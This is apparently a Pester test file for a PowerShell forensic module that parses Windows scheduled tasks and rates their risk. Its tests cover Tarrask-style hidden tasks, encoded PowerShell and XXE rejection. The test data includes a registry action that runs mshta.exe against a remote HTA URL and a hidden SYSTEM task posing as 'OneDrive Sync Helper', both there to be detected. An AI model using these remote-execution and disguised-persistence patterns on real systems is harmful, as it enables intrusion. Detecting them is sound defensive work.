BeforeAll {
    . (Join-Path $PSScriptRoot 'TestHelpers.ps1')
    Import-Module $script:ModuleManifest -Force
    $script:TasksDir = Join-Path $script:FixturesDir 'tasks'
}

Describe 'ConvertFrom-TaskXml' {
    It 'parsuje ukryte zadanie z zakodowanym PowerShellem' {
        $task = ConvertFrom-TaskXml -Path (Join-Path $script:TasksDir 'malicious_hidden.xml') -TaskPath '\OneDrive Sync Helper'

        $task.Hidden | Should -BeTrue
        $task.Enabled | Should -BeTrue
        $task.UserId | Should -Be 'S-1-5-18'
        $task.RunLevel | Should -Be 'HighestAvailable'
        $task.Triggers | Should -Be @('LogonTrigger', 'TimeTrigger')
        $task.ExecCommand | Should -Be 'powershell.exe'
        $task.ExecArguments | Should -Match '-enc'
        $task.Actions.Count | Should -Be 1
        $task.RegistrationDate | Should -Be '2026-11-30T03:14:15'
    }

    It 'parsuje zadanie Microsoftu (wylaczone, bez wyzwalaczy)' {
        $task = ConvertFrom-TaskXml -Path (Join-Path $script:TasksDir 'microsoft_defrag.xml')
        $task.Enabled | Should -BeFalse
        $task.Hidden | Should -BeFalse
        @($task.Triggers).Count | Should -Be 0
        $task.Actions[0] | Should -Be 'Exec: %windir%\system32\defrag.exe -c -h -o -$'
    }

    It 'rozpoznaje akcje ComHandler obok Exec' {
        $task = ConvertFrom-TaskXml -Path (Join-Path $script:TasksDir 'comhandler.xml')
        $task.ComClassId | Should -Be '{11111111-2222-3333-4444-555555555555}'
        $task.Actions.Count | Should -Be 2
        $task.Actions[0] | Should -BeLike 'ComHandler:*payload'
    }

    It 'czyta plik w UTF-16 z BOM (tak zapisuje je Windows)' {
        $text = (Get-Content -LiteralPath (Join-Path $script:TasksDir 'malicious_hidden.xml') -Raw).Replace('UTF-8', 'UTF-16')
        $path = Join-Path $TestDrive 'utf16-task'
        [System.IO.File]::WriteAllText($path, $text, [System.Text.Encoding]::Unicode)
        (ConvertFrom-TaskXml -Path $path).ExecCommand | Should -Be 'powershell.exe'
    }

    It 'odrzuca XML z DTD (ochrona przed XXE)' {
        { ConvertFrom-TaskXml -Path (Join-Path $script:TasksDir 'xxe_attempt.xml') } | Should -Throw
    }
}

Describe 'Ocena ryzyka zadan (Get-TaskRiskRecord)' {
    BeforeAll {
        $script:Malicious = ConvertFrom-TaskXml -Path (Join-Path $script:TasksDir 'malicious_hidden.xml') -TaskPath '\OneDrive Sync Helper'
        $script:Defrag = ConvertFrom-TaskXml -Path (Join-Path $script:TasksDir 'microsoft_defrag.xml') -TaskPath '\Microsoft\Windows\Defrag\ScheduledDefrag'
    }

    It 'zadanie ukryte technika Tarrask (brak SD) z -enc dostaje High' {
        $record = InModuleScope ForensicTriage -Parameters @{ Xml = $script:Malicious } {
            $entry = @{
                TaskPath       = '\OneDrive Sync Helper'
                Xml            = $Xml
                XmlModifiedUtc = '2026-11-30T03:14:15.0000000Z'
                Registry       = [pscustomobject]@{ TaskId = '{A}'; Index = 0; HasSecurityDescriptor = $false; ActionsFromRegistry = $null; CreatedUtc = $null; LastRunUtc = $null; LastSuccessfulRunUtc = $null; RegistryLastWriteUtc = $null }
            }
            Get-TaskRiskRecord -Entry $entry -ApiPaths @{}
        }

        $record.RiskLevel | Should -Be 'High'
        $record.RiskScore | Should -Be 100
        $reasons = $record.RiskReasons -join ' | '
        $reasons | Should -Match 'Tarrask'
        $reasons | Should -Match 'Index=0'
        $reasons | Should -Match 'EncodedCommand'
        $reasons | Should -Match 'API Harmonogramu'
        $record.Source | Should -Be 'Xml+Registry'
        $record.Triggers | Should -Be @('LogonTrigger', 'TimeTrigger')
    }

    It 'zwykle zadanie Microsoftu ma poziom Info' {
        $record = InModuleScope ForensicTriage -Parameters @{ Xml = $script:Defrag } {
            $entry = @{
                TaskPath = '\Microsoft\Windows\Defrag\ScheduledDefrag'; Xml = $Xml; XmlModifiedUtc = $null
                Registry = [pscustomobject]@{ TaskId = '{B}'; Index = 3; HasSecurityDescriptor = $true; ActionsFromRegistry = $null; CreatedUtc = $null; LastRunUtc = $null; LastSuccessfulRunUtc = $null; RegistryLastWriteUtc = $null }
            }
            Get-TaskRiskRecord -Entry $entry -ApiPaths @{ '\microsoft\windows\defrag\scheduleddefrag' = $true }
        }
        $record.RiskLevel | Should -Be 'Info'
        $record.IsMicrosoft | Should -BeTrue
    }

    It 'zadanie tylko w rejestrze (usuniety XML) jest oceniane po akcjach z wartosci binarnej' {
        $record = InModuleScope ForensicTriage {
            $entry = @{
                TaskPath = '\Updater'; Xml = $null; XmlModifiedUtc = $null
                Registry = [pscustomobject]@{ TaskId = '{C}'; Index = 1; HasSecurityDescriptor = $true; ActionsFromRegistry = 'Author | mshta.exe | http://10.0.0.5/a.hta'; CreatedUtc = $null; LastRunUtc = $null; LastSuccessfulRunUtc = $null; RegistryLastWriteUtc = $null }
            }
            Get-TaskRiskRecord -Entry $entry -ApiPaths $null
        }
        $record.Source | Should -Be 'RegistryOnly'
        $record.RiskLevel | Should -Be 'High'
        ($record.RiskReasons -join ' ') | Should -Match 'mshta'
    }

    It 'pozostalosc po usunietym zadaniu Microsoftu (Index=0, bez definicji i XML) nie jest alarmem' {
        # Taki wpis zostawiaja aktualizacje Windows - na czystym systemie bylo ich 37
        $record = InModuleScope ForensicTriage {
            $entry = @{
                TaskPath = '\Microsoft\Windows\Application Experience\AitAgent'; Xml = $null; XmlModifiedUtc = $null
                Registry = [pscustomobject]@{ TaskId = '{D}'; Index = 0; HasSecurityDescriptor = $true; HasTaskDefinition = $false; ActionsFromRegistry = $null; CreatedUtc = $null; LastRunUtc = $null; LastSuccessfulRunUtc = $null; RegistryLastWriteUtc = $null }
            }
            Get-TaskRiskRecord -Entry $entry -ApiPaths @{}
        }
        $record.Source | Should -Be 'RegistryRemnant'
        $record.RiskLevel | Should -Be 'Info'
        ($record.RiskReasons -join ' ') | Should -Not -Match 'Index=0|API Harmonogramu'
    }

    It 'pozostalosc spoza Microsoftu zostaje sladem (Low), a brak SD nadal podnosi ocene' {
        $records = InModuleScope ForensicTriage {
            foreach ($sd in @($true, $false)) {
                $entry = @{
                    TaskPath = '\Updater'; Xml = $null; XmlModifiedUtc = $null
                    Registry = [pscustomobject]@{ TaskId = '{E}'; Index = 0; HasSecurityDescriptor = $sd; HasTaskDefinition = $false; ActionsFromRegistry = $null; CreatedUtc = $null; LastRunUtc = $null; LastSuccessfulRunUtc = $null; RegistryLastWriteUtc = $null }
                }
                Get-TaskRiskRecord -Entry $entry -ApiPaths @{}
            }
        }
        $records[0].RiskLevel | Should -Be 'Low'
        $records[1].RiskLevel | Should -Be 'Medium'
        ($records[1].RiskReasons -join ' ') | Should -Match 'Tarrask'
    }
}

Describe 'ConvertFrom-TaskActionBlob' {
    It 'wyciaga polecenie i argumenty z binarnej wartosci Actions' {
        $parts = New-Object System.Collections.Generic.List[byte]
        $parts.AddRange([byte[]](3, 0))                                        # wersja
        $parts.AddRange([BitConverter]::GetBytes([int]12))
        $parts.AddRange([Text.Encoding]::Unicode.GetBytes('Author'))
        $parts.AddRange([byte[]](0x66, 0x66, 0, 0))                            # znacznik akcji Exec
        $parts.AddRange([Text.Encoding]::Unicode.GetBytes('cmd.exe'))
        $parts.AddRange([byte[]](0, 0, 1, 0))
        $parts.AddRange([Text.Encoding]::Unicode.GetBytes('/c whoami'))

        $text = InModuleScope ForensicTriage -Parameters @{ Bytes = $parts.ToArray() } {
            ConvertFrom-TaskActionBlob -Bytes $Bytes
        }
        $text | Should -Match 'Author'
        $text | Should -Match 'cmd\.exe'
        $text | Should -Match '/c whoami'
    }
}
